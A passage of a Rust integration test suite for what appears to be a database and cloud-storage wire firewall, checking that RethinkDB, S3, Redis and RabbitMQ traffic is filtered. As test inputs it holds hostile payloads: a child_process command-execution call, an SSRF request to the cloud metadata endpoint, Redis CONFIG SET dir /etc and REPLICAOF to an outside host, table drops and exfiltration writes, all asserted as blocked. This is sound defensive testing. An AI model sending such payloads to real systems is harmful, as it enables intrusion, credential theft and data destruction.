        s.write_all(q.as_bytes()).await.unwrap();
        let mut hdr = [0u8; 12];
        s.read_exact(&mut hdr).await.unwrap();
        let rtok = u64::from_le_bytes(hdr[0..8].try_into().unwrap());
        assert_eq!(rtok, tok);
        let rlen = u32::from_le_bytes(hdr[8..12].try_into().unwrap()) as usize;
        let mut body = vec![0u8; rlen];
        s.read_exact(&mut body).await.unwrap();
        serde_json::from_slice(&body).unwrap()
    }

    // A. Approved `r.table("projections")` (`[1, [15, ["projections"]], {}]`) -> `t == 1` (SUCCESS_ATOM)
    let ok_doc = send_reql(&mut client, 1001, r#"[1,[15,["projections"]],{}]"#).await;
    assert_eq!(ok_doc["t"], 1);

    // B. `r.js("require('child_process').exec('id')")` (TermType 11) -> BLOCKED (`t == 18` RUNTIME_ERROR)
    let js_err = send_reql(&mut client, 2001, r#"[1,[11,["require('child_process')"]],{}]"#).await;
    assert_eq!(js_err["t"], 18);

    // C. `r.http("http://169.254.169.254/latest/meta-data/")` (TermType 153 DB-side SSRF) -> BLOCKED (`t == 18`)
    let http_err = send_reql(
        &mut client,
        2002,
        r#"[1,[153,["http://169.254.169.254/latest/meta-data/"]],{}]"#,
    )
    .await;
    assert_eq!(http_err["t"], 18);

    // D. `r.db("rethinkdb").table("users")` & global-optarg `{"db":[14,["rethinkdb"]]}` -> BLOCKED (`t == 18`)
    let sys_err1 = send_reql(&mut client, 2003, r#"[1,[15,[[14,["rethinkdb"]],"users"]],{}]"#).await;
    assert_eq!(sys_err1["t"], 18);
    let sys_err2 = send_reql(
        &mut client,
        2004,
        r#"[1,[15,["projections"]],{"db":[14,["rethinkdb"]]}]"#,
    )
    .await;
    assert_eq!(sys_err2["t"], 18);

    // E. `TABLE_DROP` (TermType 61) & unallowlisted table `r.table("shadow_payroll")` -> BLOCKED (`t == 18`)
    let drop_err = send_reql(&mut client, 2005, r#"[1,[61,["projections"]],{}]"#).await;
    assert_eq!(drop_err["t"], 18);
    let tbl_err = send_reql(&mut client, 2006, r#"[1,[15,["shadow_payroll"]],{}]"#).await;
    assert_eq!(tbl_err["t"], 18);

    // Prove ZERO of the 6 blocked ReQL attacks reached the mock RethinkDB server.
    assert_eq!(*upstream_queries.lock().unwrap(), 1);

    // F. Approved `.changes()` reactive subscription (`[1,[152,[[15,["outbox_events"]]]],{}]`) -> canary event severed.
    let chg_canary = send_reql(&mut client, 1002, r#"[1,[152,[[15,["outbox_events"]]]],{}]"#).await;
    assert_eq!(chg_canary["t"], 18, "canary leak inside .changes() stream must trigger RUNTIME_ERROR sever");

    let t = fw.telemetry.lock().unwrap().clone();
    assert_eq!(t.handshake_downgrade_blocks, 1);
    assert_eq!(t.allowed_queries.len(), 2);
    assert_eq!(t.blocked_queries.len(), 6);
    assert_eq!(t.canary_trips, 1);

    let _ = std::fs::remove_dir_all(&dir);
}

#[tokio::test]
async fn s3_wire_gateway_signs_sigv4_seals_aead_objects_and_blocks_wrong_bucket_acl_dlp_and_tamper() {
    use adamant_capsule::{S3_AEAD_MAGIC, S3GatewayConfig, S3WireGateway};
    use adamant_protocol::S3Policy;
    use std::collections::HashMap;
    use std::sync::{Arc, Mutex};
    use tokio::io::{AsyncReadExt, AsyncWriteExt};

    let storage: Arc<Mutex<HashMap<String, Vec<u8>>>> = Arc::new(Mutex::new(HashMap::new()));
    let sigv4_seen = Arc::new(Mutex::new(0usize));
    let storage_srv = Arc::clone(&storage);
    let sigv4_srv = Arc::clone(&sigv4_seen);

    let mock_s3 = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let s3_up_addr = mock_s3.local_addr().unwrap();

    tokio::spawn(async move {
        while let Ok((mut s, _)) = mock_s3.accept().await {
            let st = Arc::clone(&storage_srv);
            let sv = Arc::clone(&sigv4_srv);
            tokio::spawn(async move {
                let mut buf = Vec::new();
                let mut tmp = [0u8; 4096];
                let hdr_end = loop {
                    let Ok(n) = s.read(&mut tmp).await else { return };
                    if n == 0 {
                        return;
                    }
                    buf.extend_from_slice(&tmp[..n]);
                    if let Some(p) = buf.windows(4).position(|w| w == b"\r\n\r\n") {
                        break p;
                    }
                };
                let head = String::from_utf8_lossy(&buf[..hdr_end]).to_string();
                let mut lines = head.split("\r\n");
                let first = lines.next().unwrap_or("");
                let mut parts = first.split_whitespace();
                let method = parts.next().unwrap_or("");
                let path = parts.next().unwrap_or("");

                let mut clen = 0usize;
                let mut has_sigv4 = false;
                for l in lines {
                    if let Some((k, v)) = l.split_once(':') {
                        if k.trim().eq_ignore_ascii_case("content-length") {
                            clen = v.trim().parse().unwrap_or(0);
                        }
                        if k.trim().eq_ignore_ascii_case("authorization")
                            && v.contains("AWS4-HMAC-SHA256 Credential=AKIAIOSFODNN7EXAMPLE/")
                        {
                            has_sigv4 = true;
                        }
                    }
                }
                assert!(has_sigv4, "mock S3 must receive supervisor-signed SigV4 header");
                *sv.lock().unwrap() += 1;

                let mut body = buf[hdr_end + 4..].to_vec();
                while body.len() < clen {
                    let n = s.read(&mut tmp).await.unwrap();
                    if n == 0 {
                        break;
                    }
                    body.extend_from_slice(&tmp[..n]);
                }

                match method {
                    "PUT" => {
                        st.lock().unwrap().insert(path.to_string(), body);
                        let _ = s
                            .write_all(b"HTTP/1.1 200 OK\r\nETag: \"1\"\r\nContent-Length: 0\r\nConnection: close\r\n\r\n")
                            .await;
                    }
                    "GET" => {
                        let found = st.lock().unwrap().get(path).cloned();
                        if let Some(bytes) = found {
                            let hdr = format!(
                                "HTTP/1.1 200 OK\r\nContent-Type: application/octet-stream\r\nContent-Length: {}\r\nConnection: close\r\n\r\n",
                                bytes.len()
                            );
                            let _ = s.write_all(hdr.as_bytes()).await;
                            let _ = s.write_all(&bytes).await;
                        } else {
                            let _ = s
                                .write_all(b"HTTP/1.1 404 Not Found\r\nContent-Length: 0\r\nConnection: close\r\n\r\n")
                                .await;
                        }
                    }
                    _ => {}
                }
            });
        }
    });

    let gw = S3WireGateway::new(S3GatewayConfig {
        policy: S3Policy {
            region: "us-east-1".into(),
            allowed_bucket: "corp-vault".into(),
            allowed_prefixes: vec!["tenants/alpha/".into()],
            encrypt_objects: true,
            max_object_bytes: 1024 * 1024,
        },
        upstream_endpoint: format!("http://{s3_up_addr}"),
        access_key_id: "AKIAIOSFODNN7EXAMPLE".into(),
        secret_access_key: "wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY".into(),
        session_token: None,
        object_encryption_key: [0x33u8; 32],
        allow_plaintext_loopback_upstream: true,
        pinned_upstream_addr: Some(s3_up_addr),
        extra_upstream_roots: Vec::new(),
    });
    let gw_addr = gw.clone().spawn("127.0.0.1:0").await.unwrap();
    let http = reqwest::Client::new();

    // 1. Valid PUT without any AWS credentials on the client -> SigV4 signed & ChaCha20-Poly1305 encrypted
    let put_ok = http
        .put(format!("http://{gw_addr}/corp-vault/tenants/alpha/invoice.bin"))
        .body("confidential-customer-invoice-payload")
        .send()
        .await
        .unwrap();
    assert_eq!(put_ok.status().as_u16(), 200);

    // Prove raw bytes stored on S3 start with ADMS3V1\0 ciphertext and contain zero plaintext
    let stored_raw = storage
        .lock()
        .unwrap()
        .get("/corp-vault/tenants/alpha/invoice.bin")
        .cloned()
        .expect("stored ciphertext");
    assert_eq!(&stored_raw[..8], &S3_AEAD_MAGIC);
    assert!(!String::from_utf8_lossy(&stored_raw).contains("confidential-customer-invoice"));

    // 2. Valid GET transparently verifies AAD + Poly1305 tag and returns original plaintext
    let get_ok = http
        .get(format!("http://{gw_addr}/corp-vault/tenants/alpha/invoice.bin"))
        .send()
        .await
        .unwrap();
    assert_eq!(get_ok.status().as_u16(), 200);
    assert_eq!(get_ok.text().await.unwrap(), "confidential-customer-invoice-payload");

    // 3. Wrong bucket, wrong prefix, ?acl subresource, and canary leak -> all blocked with 403 pre-dial
    let wrong_bucket = http
        .put(format!("http://{gw_addr}/attacker-bucket/tenants/alpha/loot.bin"))
        .body("data")
        .send()
        .await
        .unwrap();
    assert_eq!(wrong_bucket.status().as_u16(), 403);

    let wrong_prefix = http
        .put(format!("http://{gw_addr}/corp-vault/tenants/beta/loot.bin"))
        .body("data")
        .send()
        .await
        .unwrap();
    assert_eq!(wrong_prefix.status().as_u16(), 403);

    let acl_attempt = http
        .put(format!("http://{gw_addr}/corp-vault/tenants/alpha/invoice.bin?acl"))
        .body("public-read")
        .send()
        .await
        .unwrap();
    assert_eq!(acl_attempt.status().as_u16(), 403);

    let canary_attempt = http
        .put(format!("http://{gw_addr}/corp-vault/tenants/alpha/dump.txt"))
        .body("stolen row CANARY_SECRET_S3_88")
        .send()
        .await
        .unwrap();
    assert_eq!(canary_attempt.status().as_u16(), 403);

    // Confirm none of the 4 blocked requests reached the upstream S3 server
    assert_eq!(*sigv4_seen.lock().unwrap(), 2);

    // 4. Tamper 1 byte of ciphertext directly on S3 -> GET fails closed with 502
    storage
        .lock()
        .unwrap()
        .get_mut("/corp-vault/tenants/alpha/invoice.bin")
        .unwrap()[22] ^= 0xFF;
    let tampered_get = http
        .get(format!("http://{gw_addr}/corp-vault/tenants/alpha/invoice.bin"))
        .send()
        .await
        .unwrap();
    assert_eq!(tampered_get.status().as_u16(), 502);
}

#[tokio::test]
async fn redis_wire_firewall_injects_supervisor_auth_enforces_key_prefix_and_blocks_eval_config_replicaof_and_canaries() {
    use adamant_capsule::{RedisFirewallConfig, RedisWireFirewall, encode_resp_command};
    use adamant_protocol::RedisPolicy;
    use tokio::io::{AsyncReadExt, AsyncWriteExt};

    let mock_redis = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let redis_up_addr = mock_redis.local_addr().unwrap();

    tokio::spawn(async move {
        while let Ok((mut s, _)) = mock_redis.accept().await {
            tokio::spawn(async move {
                let mut authed = false;
                let mut buf = [0u8; 2048];
                while let Ok(n) = s.read(&mut buf).await {
                    if n == 0 {
                        break;
                    }
                    let req = String::from_utf8_lossy(&buf[..n]);
                    if req.contains("AUTH") && req.contains("sup3r-redis-secret") {
                        authed = true;
                        let _ = s.write_all(b"+OK\r\n").await;
                    } else if !authed {
                        let _ = s.write_all(b"-NOAUTH Authentication required.\r\n").await;
                    } else if req.contains("orders:canary") {
                        let _ = s.write_all(b"$22\r\nCANARY_SECRET_REDIS_77\r\n").await;
                    } else if req.contains("GET") {
                        let _ = s.write_all(b"$9\r\nclean-val\r\n").await;
                    } else {
                        let _ = s.write_all(b"+OK\r\n").await;
                    }
                }
            });
        }
    });

    let fw = RedisWireFirewall::new(
        RedisFirewallConfig {
            policy: RedisPolicy {
                required_key_prefix: "orders:".into(),
                allow_streams: true,
                allow_pubsub: true,
                max_frame_bytes: 65_536,
            },
            auth_username: None,
            auth_password: Some("sup3r-redis-secret".into()),
            canary_tokens: vec!["CANARY_SECRET_".into()],
            use_upstream_tls: false,
            upstream_tls_server_name: None,
            extra_upstream_roots: Vec::new(),
        },
        redis_up_addr.to_string(),
    );
    let fw_addr = fw.clone().spawn("127.0.0.1:0").await.unwrap();

    let mut client = tokio::net::TcpStream::connect(fw_addr).await.unwrap();
    let mut rbuf = [0u8; 512];

    // 1. Valid prefixed SET & GET succeed without client knowing Redis password
    client
        .write_all(&encode_resp_command(&[b"SET", b"orders:101", b"clean-val"]))
        .await
        .unwrap();
    let n = client.read(&mut rbuf).await.unwrap();
    assert_eq!(&rbuf[..n], b"+OK\r\n");

    client
        .write_all(&encode_resp_command(&[b"GET", b"orders:101"]))
        .await
        .unwrap();
    let n = client.read(&mut rbuf).await.unwrap();
    assert_eq!(&rbuf[..n], b"$9\r\nclean-val\r\n");

    // 2. Dangerous commands (EVAL, CONFIG, REPLICAOF, KEYS, PSUBSCRIBE) -> blocked
    for bad in [
        vec![b"EVAL".as_slice(), b"return 1", b"0"],
        vec![b"CONFIG", b"SET", b"dir", b"/etc"],
        vec![b"REPLICAOF", b"198.51.100.1", b"6379"],
        vec![b"KEYS", b"*"],
        vec![b"PSUBSCRIBE", b"*"],
    ] {
        client.write_all(&encode_resp_command(&bad)).await.unwrap();
        let n = client.read(&mut rbuf).await.unwrap();
        assert!(rbuf[..n].starts_with(b"-ERR ADAMANT Redis policy denied command"));
    }

    // 3. Cross-tenant / cross-service key prefix violations -> blocked
    for bad_key in [
        vec![b"GET".as_slice(), b"billing:101"],
        vec![b"MGET", b"orders:101", b"billing:101"],
    ] {
        client.write_all(&encode_resp_command(&bad_key)).await.unwrap();
        let n = client.read(&mut rbuf).await.unwrap();
        assert!(rbuf[..n].starts_with(b"-ERR ADAMANT Redis key namespace violation"));
    }

    // 4. Upstream canary leak severed
    client
        .write_all(&encode_resp_command(&[b"GET", b"orders:canary"]))
        .await
        .unwrap();
    let n = client.read(&mut rbuf).await.unwrap();
    assert!(rbuf[..n].starts_with(b"-ERR ADAMANT Redis canary tripwire"));

    let t = fw.telemetry.lock().unwrap().clone();
    assert_eq!(t.allowed_commands, 3);
    assert_eq!(t.blocked_commands, 5);
    assert_eq!(t.blocked_key_prefix_violations, 2);
    assert_eq!(t.canary_tripwire_blocks, 1);
}

#[tokio::test]
async fn rabbitmq_amqp_firewall_rewrites_sasl_pins_vhost_and_blocks_wildcard_bind_delete_and_canaries() {
    use adamant_capsule::{AMQP_0_9_1_HEADER, AmqpFirewallConfig, AmqpWireFirewall};
    use adamant_protocol::RabbitMqPolicy;
    use std::sync::{Arc, Mutex};
    use tokio::io::{AsyncReadExt, AsyncWriteExt};

    fn make_amqp_frame(ftype: u8, chan: u16, payload: &[u8]) -> Vec<u8> {
        let mut f = Vec::with_capacity(8 + payload.len());
        f.push(ftype);
        f.extend_from_slice(&chan.to_be_bytes());
        f.extend_from_slice(&(payload.len() as u32).to_be_bytes());
        f.extend_from_slice(payload);
        f.push(0xCE);
        f
    }

    let sasl_verified = Arc::new(Mutex::new(false));
    let sasl_srv = Arc::clone(&sasl_verified);
    let mock_mq = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let mq_up_addr = mock_mq.local_addr().unwrap();

    tokio::spawn(async move {
        while let Ok((mut s, _)) = mock_mq.accept().await {
            let sv = Arc::clone(&sasl_srv);
            tokio::spawn(async move {
                let mut hdr = [0u8; 8];
                if s.read_exact(&mut hdr).await.is_err() || hdr != AMQP_0_9_1_HEADER {
                    return;
                }
                let mut fhdr = [0u8; 7];
                while s.read_exact(&mut fhdr).await.is_ok() {
                    let sz = u32::from_be_bytes([fhdr[3], fhdr[4], fhdr[5], fhdr[6]]) as usize;
                    let mut p = vec![0u8; sz + 1];
                    if s.read_exact(&mut p).await.is_err() {
                        break;
                    }
                    if fhdr[0] == 1 && p.len() >= 4 {
                        let cid = u16::from_be_bytes([p[0], p[1]]);
                        let mid = u16::from_be_bytes([p[2], p[3]]);
                        if (cid, mid) == (10, 11)
                            && String::from_utf8_lossy(&p).contains("\0prod_mq_svc\0prod_mq_pass")
                        {
                            *sv.lock().unwrap() = true;
                        }
                    }
                    // Echo a trivial heartbeat back so client knows frame was accepted
                    let _ = s.write_all(&make_amqp_frame(8, 0, &[])).await;
                }
            });
        }
    });

    let fw = AmqpWireFirewall::new(
        AmqpFirewallConfig {
            policy: RabbitMqPolicy {
                allowed_vhost: "/orders".into(),
                allowed_publish_exchanges: vec!["orders.events".into()],
                allowed_consume_queues: vec!["orders.worker".into()],
                allow_wildcard_bindings: false,
                max_message_bytes: 65_536,
            },
            sasl_username: Some("prod_mq_svc".into()),
            sasl_password: Some("prod_mq_pass".into()),
            canary_tokens: vec!["CANARY_SECRET_".into()],
            use_upstream_tls: false,
            upstream_tls_server_name: None,
            extra_upstream_roots: Vec::new(),
        },
        mq_up_addr.to_string(),
    );
    let fw_addr = fw.clone().spawn("127.0.0.1:0").await.unwrap();

    // 1. Valid session: StartOk (client passes dummy guest/guest -> rewritten!), Open("/orders"), Queue.Bind("orders.worker", "orders.events", "order.created")
    let mut c1 = tokio::net::TcpStream::connect(fw_addr).await.unwrap();
    c1.write_all(&AMQP_0_9_1_HEADER).await.unwrap();

    let mut start_ok = Vec::new();
    start_ok.extend_from_slice(&10u16.to_be_bytes());
    start_ok.extend_from_slice(&11u16.to_be_bytes());
    start_ok.extend_from_slice(&0u32.to_be_bytes()); // empty client-properties table
    start_ok.push(5);
    start_ok.extend_from_slice(b"PLAIN");
    let dummy_sasl = b"\0guest\0guest";
    start_ok.extend_from_slice(&(dummy_sasl.len() as u32).to_be_bytes());
    start_ok.extend_from_slice(dummy_sasl);
    start_ok.push(5);
    start_ok.extend_from_slice(b"en_US");
    c1.write_all(&make_amqp_frame(1, 0, &start_ok)).await.unwrap();
    let mut hb = [0u8; 8];
    c1.read_exact(&mut hb).await.unwrap();
    assert!(*sasl_verified.lock().unwrap(), "supervisor must rewrite SASL PLAIN credentials");

    let mut open_ok = vec![0, 10, 0, 40, 7];
    open_ok.extend_from_slice(b"/orders");
    open_ok.extend_from_slice(&[0, 0]);
    c1.write_all(&make_amqp_frame(1, 0, &open_ok)).await.unwrap();
    c1.read_exact(&mut hb).await.unwrap();

    let mut bind_ok = vec![0, 50, 0, 20, 0, 0, 13];
    bind_ok.extend_from_slice(b"orders.worker");
    bind_ok.push(13);
    bind_ok.extend_from_slice(b"orders.events");
    bind_ok.push(13);
    bind_ok.extend_from_slice(b"order.created");
    bind_ok.push(0);
    bind_ok.extend_from_slice(&0u32.to_be_bytes());
    c1.write_all(&make_amqp_frame(1, 1, &bind_ok)).await.unwrap();
    c1.read_exact(&mut hb).await.unwrap();

    // Now send wildcard `#` Queue.Bind wiretap on the same connection -> severed
    let mut bind_wild = vec![0, 50, 0, 20, 0, 0, 13];
    bind_wild.extend_from_slice(b"orders.worker");
    bind_wild.push(13);
    bind_wild.extend_from_slice(b"orders.events");
    bind_wild.push(1);
    bind_wild.extend_from_slice(b"#");
    bind_wild.push(0);
    bind_wild.extend_from_slice(&0u32.to_be_bytes());
    c1.write_all(&make_amqp_frame(1, 1, &bind_wild)).await.unwrap();
    let mut eof_buf = [0u8; 16];
    let n_wild = c1.read(&mut eof_buf).await.unwrap();
    assert_eq!(n_wild, 0);

    // 2. Wrong vhost `/admin` -> blocked
    let mut c2 = tokio::net::TcpStream::connect(fw_addr).await.unwrap();
    c2.write_all(&AMQP_0_9_1_HEADER).await.unwrap();
    let mut open_bad = vec![0, 10, 0, 40, 6];
    open_bad.extend_from_slice(b"/admin");
    open_bad.extend_from_slice(&[0, 0]);
    c2.write_all(&make_amqp_frame(1, 0, &open_bad)).await.unwrap();
    assert_eq!(c2.read(&mut eof_buf).await.unwrap(), 0);

    // 3. Canary leak in Content-Body -> blocked
    let mut c3 = tokio::net::TcpStream::connect(fw_addr).await.unwrap();
    c3.write_all(&AMQP_0_9_1_HEADER).await.unwrap();
    c3.write_all(&make_amqp_frame(3, 1, b"{\"leak\":\"CANARY_SECRET_MQ_99\"}"))
        .await
        .unwrap();
    assert_eq!(c3.read(&mut eof_buf).await.unwrap(), 0);

    let t = fw.telemetry.lock().unwrap().clone();
    assert_eq!(t.allowed_frames, 3);
    assert_eq!(t.blocked_wildcard_or_admin, 1);
    assert_eq!(t.blocked_protocol_or_vhost, 1);
    assert_eq!(t.canary_or_budget_blocks, 1);
}

#[tokio::test]
async fn operational_capabilities_phantom_egress_multi_replica_cluster_webhooks_hot_key_rotation_and_metrics() {
    use adamant_api_audit::client::{AuditHttpClient, RequestOverrides};
    use adamant_benchmarks::{
        fixtures::build_gold_environment, flawed_api::spawn_flawed_server,
    };
    use adamant_capsule::{
        CapsuleGateConfig, CapsuleOpsMetrics, CapsuleRuntimeExtensions, DomainEgressProxy,
        DynamicCallerTrustOverlay, DynamicCallerTrustStore, EgressPhantomCredential,
        PgWireFirewall, RedisFirewallConfig, RedisWireFirewall, SqlFirewallConfig,
        spawn_capsule_http_gate_with_extensions, spawn_ops_metrics_listener,
    };
    use adamant_protocol::{
        AuditIdentity, EgressPolicy, OpenApiSpec, RedisPolicy, WebhookIngressPolicy,
        WebhookRoutePolicy, WebhookSignatureScheme, encrypt_envelope, generate_identity_keys,
        generate_nonce_hex, hmac_sha256_hex, sign_http_request,
    };
    use std::collections::{BTreeMap, HashMap};
    use std::sync::{Arc, Mutex};
    use tokio::io::{AsyncReadExt, AsyncWriteExt};

    // --- PART A: Outbound SaaS Phantom Credential Injection ---
    let ca_key = rcgen::KeyPair::generate().unwrap();
    let mut ca_params = rcgen::CertificateParams::default();
    ca_params.is_ca = rcgen::IsCa::Ca(rcgen::BasicConstraints::Constrained(0));
    let ca_cert = ca_params.self_signed(&ca_key).unwrap();
    let leaf_key = rcgen::KeyPair::generate().unwrap();
    let leaf_params = rcgen::CertificateParams::new(vec!["api.stripe.com".to_string()]).unwrap();
    let leaf_cert = leaf_params.signed_by(&leaf_key, &ca_cert, &ca_key).unwrap();

    #[allow(deprecated)]
    let provider = Arc::new(rustls::crypto::ring::default_provider());
    let mut srv_tls_cfg = rustls::ServerConfig::builder_with_provider(Arc::clone(&provider))
        .with_safe_default_protocol_versions()
        .unwrap()
        .with_no_client_auth()
        .with_single_cert(
            vec![
                rustls_pki_types::CertificateDer::from(leaf_cert.der().to_vec()),
                rustls_pki_types::CertificateDer::from(ca_cert.der().to_vec()),
            ],
            rustls_pki_types::PrivateKeyDer::Pkcs8(rustls_pki_types::PrivatePkcs8KeyDer::from(
                leaf_key.serialize_der(),
            )),
        )
        .unwrap();
    srv_tls_cfg.alpn_protocols = vec![b"http/1.1".to_vec()];
    let acceptor = tokio_rustls::TlsAcceptor::from(Arc::new(srv_tls_cfg));
    let stripe_listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let stripe_addr = stripe_listener.local_addr().unwrap();
    let stripe_authed_hits = Arc::new(Mutex::new(0usize));
    let stripe_hits_cl = Arc::clone(&stripe_authed_hits);

    tokio::spawn(async move {
        while let Ok((tcp, _)) = stripe_listener.accept().await {
            let acc = acceptor.clone();
            let hits = Arc::clone(&stripe_hits_cl);
            tokio::spawn(async move {
                let Ok(mut tls) = acc.accept(tcp).await else { return };
                let mut b = [0u8; 4096];
                let Ok(n) = tls.read(&mut b).await else { return };
                let req_s = String::from_utf8_lossy(&b[..n]);
                if req_s.contains("Authorization: Bearer sk_live_PHANTOM_SUPERVISOR_SECRET_777") {
                    *hits.lock().unwrap() += 1;
                    let _ = tls
                        .write_all(b"HTTP/1.1 200 OK\r\nContent-Type: application/json\r\nContent-Length: 13\r\nConnection: close\r\n\r\n{\"paid\":true}")
                        .await;
                } else {
                    let _ = tls
                        .write_all(b"HTTP/1.1 401 Unauthorized\r\nContent-Length: 0\r\nConnection: close\r\n\r\n")
                        .await;
                }
                let _ = tls.shutdown().await;
            });
        }
    });

    let phantom_proxy = DomainEgressProxy::new(
        EgressPolicy {
            default_deny: true,
            allowed_domains: vec!["POST https://api.stripe.com/v1/charges".into()],
        },
        true,
    )
    .with_pinned_endpoint("api.stripe.com", stripe_addr)
    .with_upstream_root_ca_der(ca_cert.der().to_vec())
    .with_phantom_credentials(vec![EgressPhantomCredential {
        domain: "api.stripe.com".into(),
        path_prefix: "/v1/".into(),
        header_name: "Authorization".into(),
        header_value: "Bearer sk_live_PHANTOM_SUPERVISOR_SECRET_777".into(),
    }]);
    let ca_pem = phantom_proxy.ephemeral_ca_cert_pem().to_string();
    let proxy_addr = phantom_proxy.clone().spawn("127.0.0.1:0").await.unwrap();

    let ephem_cert = reqwest::Certificate::from_pem(ca_pem.as_bytes()).unwrap();
    let proxied_http = reqwest::Client::builder()
        .proxy(reqwest::Proxy::https(format!("http://{proxy_addr}")).unwrap())
        .add_root_certificate(ephem_cert)
        .build()
        .unwrap();

    // App sends zero Authorization header -> supervisor injects phantom key -> 200 OK
    let phantom_resp = proxied_http
        .post("https://api.stripe.com/v1/charges")
        .header("content-type", "application/json")
        .body("{\"amount\":2500}")
        .send()
        .await
        .unwrap();
    assert_eq!(phantom_resp.status().as_u16(), 200);
    assert_eq!(*stripe_authed_hits.lock().unwrap(), 1);
    assert_eq!(
        phantom_proxy
            .telemetry
            .lock()
            .unwrap()
            .l7_phantom_credential_injections,
        1
    );

    // --- PART B, C, D: Multi-Replica Cluster + Verified Webhooks + Hot Key Rotation + Ops Metrics ---
    // Spawn lightweight in-memory RESP Redis mock for shared cluster nonces & Idempotency-Key state
    let kv_store: Arc<Mutex<HashMap<String, String>>> = Arc::new(Mutex::new(HashMap::new()));
    let kv_srv = Arc::clone(&kv_store);
    let redis_srv = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let redis_srv_addr = redis_srv.local_addr().unwrap();

    tokio::spawn(async move {
        while let Ok((mut s, _)) = redis_srv.accept().await {
            let kv = Arc::clone(&kv_srv);
            tokio::spawn(async move {
                let mut buf = [0u8; 4096];
                while let Ok(n) = s.read(&mut buf).await {
                    if n == 0 {
                        break;
                    }
                    let text = String::from_utf8_lossy(&buf[..n]);
                    let lines: Vec<&str> = text.split("\r\n").collect();
                    let mut bulk_vals = Vec::new();
                    let mut i = 1;
                    while i + 1 < lines.len() {
                        if lines[i].starts_with('$') {
                            bulk_vals.push(lines[i + 1]);
                            i += 2;
                        } else {
                            i += 1;
                        }
                    }
                    if bulk_vals.is_empty() {
                        continue;
                    }
                    match bulk_vals[0] {
                        "SET" if bulk_vals.contains(&"NX") => {
                            let k = bulk_vals[1].to_string();
                            let v = bulk_vals[2].to_string();
                            let inserted = {
                                let mut map = kv.lock().unwrap();
                                if let std::collections::hash_map::Entry::Vacant(e) = map.entry(k) {
                                    e.insert(v);
                                    true
                                } else {
                                    false
                                }
                            };
                            if inserted {
                                let _ = s.write_all(b"+OK\r\n").await;
                            } else {
                                let _ = s.write_all(b"$-1\r\n").await;
                            }
                        }
                        "SET" => {
                            kv.lock()
                                .unwrap()
                                .insert(bulk_vals[1].to_string(), bulk_vals[2].to_string());
                            let _ = s.write_all(b"+OK\r\n").await;
                        }
                        "GET" => {
                            let found = kv.lock().unwrap().get(bulk_vals[1]).cloned();
                            if let Some(v) = found {
                                let reply = format!("${}\r\n{}\r\n", v.len(), v);
                                let _ = s.write_all(reply.as_bytes()).await;
                            } else {
                                let _ = s.write_all(b"$-1\r\n").await;
                            }
                        }
                        _ => {
                            let _ = s.write_all(b"+OK\r\n").await;
                        }
                    }
                }
            });
        }
    });

    let cluster_redis_fw = RedisWireFirewall::new(
        RedisFirewallConfig {
            policy: RedisPolicy {
                required_key_prefix: "cluster:".into(),
                allow_streams: false,
                allow_pubsub: false,
                max_frame_bytes: 65_536,
            },
            auth_username: None,
            auth_password: None,
            canary_tokens: Vec::new(),
            use_upstream_tls: false,
            upstream_tls_server_name: None,
            extra_upstream_roots: Vec::new(),
        },
        redis_srv_addr.to_string(),
    );

    let legacy_url = spawn_flawed_server().await.unwrap();
    let mut env = build_gold_environment(&legacy_url, "openapi_cluster.json");
    env.manifest.webhook_ingress = Some(WebhookIngressPolicy {
        routes: vec![WebhookRoutePolicy {
            provider_id: "stripe".into(),
            path: "/webhooks/stripe".into(),
            signature_scheme: WebhookSignatureScheme::StripeV1,
            max_timestamp_skew_secs: 300,
        }],
    });
    env.openapi_json["paths"]["/webhooks/stripe"] = serde_json::json!({
        "post": {
            "requestBody": {
                "required": true,
                "content": {
                    "application/json": {
                        "schema": {
                            "type": "object",
                            "additionalProperties": false,
                            "required": ["event_type", "amount"],
                            "properties": {
                                "event_type": { "type": "string", "minLength": 1, "maxLength": 64 },
                                "amount": { "type": "integer", "minimum": 1, "maximum": 1000000 }
                            }
                        }
                    }
                }
            },
            "responses": { "200": { "description": "ok" } }
        }
    });
    let openapi = OpenApiSpec::from_value(env.openapi_json.clone());
    env.manifest.app.openapi_sha256 = Some(openapi.canonical_sha256());

    let prev_x25519 = generate_identity_keys();
    let callers_file = std::env::temp_dir().join(format!("callers-{}.toml", uuid::Uuid::new_v4()));
    std::fs::write(&callers_file, "revoked_key_ids = []\nidentities = []\n").unwrap();
    let trust_store = DynamicCallerTrustStore::from_file(&callers_file).unwrap();

    let mut wh_secrets = BTreeMap::new();
    wh_secrets.insert("stripe".into(), "whsec_live_9876543210abcdef9876543210".into());

    let shared_metrics = Arc::new(CapsuleOpsMetrics::default());
    let shared_cluster_secret = [0x91u8; 32];

    let build_ext = || CapsuleRuntimeExtensions {
        previous_server_x25519_secret_hex: Some(prev_x25519.x25519_secret_hex.clone()),
        cluster_handle_secret: Some(shared_cluster_secret),
        cluster_redis: Some(cluster_redis_fw.clone()),
        cluster_redis_prefix: "cluster:".into(),
        webhook_secrets: wh_secrets.clone(),
        dynamic_trust_store: Some(trust_store.clone()),
        ops_metrics: Arc::clone(&shared_metrics),
        redis_firewall: Some(cluster_redis_fw.clone()),
        rabbitmq_firewall: None,
        s3_gateway: None,
        rethinkdb_firewall: None,
        ..Default::default()
    };

    let base_gate_cfg = CapsuleGateConfig {
        manifest: env.manifest.clone(),
        openapi,
        server_ed25519_signing_hex: env.server.ed25519_signing_hex.clone(),
        server_x25519_secret_hex: env.server.x25519_secret_hex.clone(),
        upstream_base_url: legacy_url,
        upstream_unix_socket: None,
        internal_capability_token: None,
        allowed_fs_prefixes: Vec::new(),
        egress_proxy: None,
        sql_firewall: Some(PgWireFirewall::new(
            SqlFirewallConfig {
                policy: env.manifest.sql_policy.clone(),
                reject_inline_literals: true,
                max_rows_per_query: 50,
                canary_tokens: Vec::new(),
            },
            "127.0.0.1:9",
        )),
    };

    let replica_a =
        spawn_capsule_http_gate_with_extensions(base_gate_cfg.clone(), build_ext(), "127.0.0.1:0")
            .await
            .unwrap();
    let replica_b =
        spawn_capsule_http_gate_with_extensions(base_gate_cfg, build_ext(), "127.0.0.1:0")
            .await
            .unwrap();
    let metrics_addr = spawn_ops_metrics_listener("127.0.0.1:0", build_ext())
        .await
        .unwrap();

    let mut manifest_a = env.manifest.clone();
